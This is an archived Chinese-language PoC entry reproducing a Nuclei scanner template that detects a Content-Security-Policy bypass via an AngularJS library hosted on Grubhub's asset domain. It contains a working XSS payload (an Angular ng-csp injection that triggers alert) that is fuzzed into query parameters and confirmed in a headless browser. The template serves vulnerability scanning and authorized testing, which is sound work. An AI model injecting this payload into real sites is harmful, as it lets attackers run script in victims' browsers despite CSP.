---
title: 'grubhub-assets-csp-bypass: Content-Security-Policy Bypass - Grubhub Assets'
cve: ''
severity: 中危
type: ''
vendor: ''
product: grubhub
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/grubhub-assets-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/WZlgHhOjein-BsZS0sUdNlCh0lV9kv0s4vm5rhKAqo-7-zcPY5t6KFerZhRFXmprk7H79JznMlL-uKrew9N4xWtxuFIr9Dg-ZmtqY1lilO9Sbs7XHMQ
references:
- https://github.com/search?q=grubhub-assets-csp-bypass
- https://www.ghostlulz.com/blog/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://cspbypass.com/
- https://github.com/Mehdi0x90/Web_Hacking/blob/main/CSP%20Bypass.md
- https://www.thehacker.recipes/web/config/http-headers/csp-content-security-policy
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://labs.detectify.com/how-to/using-google-analytics-for-data-extraction/
- https://github.com/GangGreenTemperTatum/csp-auditor/blob/main/data/csp-bypass-data.tsv
---

# grubhub-assets-csp-bypass: Content-Security-Policy Bypass - Grubhub Assets

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WZlgHhOjein-BsZS0sUdNlCh0lV9kv0s4vm5rhKAqo-7-zcPY5t6KFerZhRFXmprk7H79JznMlL-uKrew9N4xWtxuFIr9Dg-ZmtqY1lilO9Sbs7XHMQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：grubhub
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: grubhub-assets-csp-bypass

info:
  name: Content-Security-Policy Bypass - Grubhub Assets
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,grubhub-assets,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "grubhub.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: grubhub_assets_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="https://assets.grubhub.com/libs/js/angular/1.8.3/angular.min.js"></script><input autofocus ng-focus="$event.composedPath()|orderBy:\'[].constructor.from([1],alert)\'"></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "grubhub_assets_csp_xss == true"
# digest: 4a0a0047304502205c66b3a79860bcd275ded49843831197d6ce9343fb85eb5347b08e06b3991168022100fa058ff1b61234d5c80820dd37bccc60f550301e79ba374f799cd26b393d5e13:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_grubhub-assets-csp-bypass-content-security-policy-bypass-grubhub-assets.yaml`](../../pocs/2025/2025_grubhub-assets-csp-bypass-content-security-policy-bypass-grubhub-assets.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/grubhub-assets-csp-bypass.yaml
- https://github.com/search?q=grubhub-assets-csp-bypass
- https://www.ghostlulz.com/blog/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://cspbypass.com/
- https://github.com/Mehdi0x90/Web_Hacking/blob/main/CSP%20Bypass.md
- https://www.thehacker.recipes/web/config/http-headers/csp-content-security-policy
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://labs.detectify.com/how-to/using-google-analytics-for-data-extraction/
- https://github.com/GangGreenTemperTatum/csp-auditor/blob/main/data/csp-bypass-data.tsv
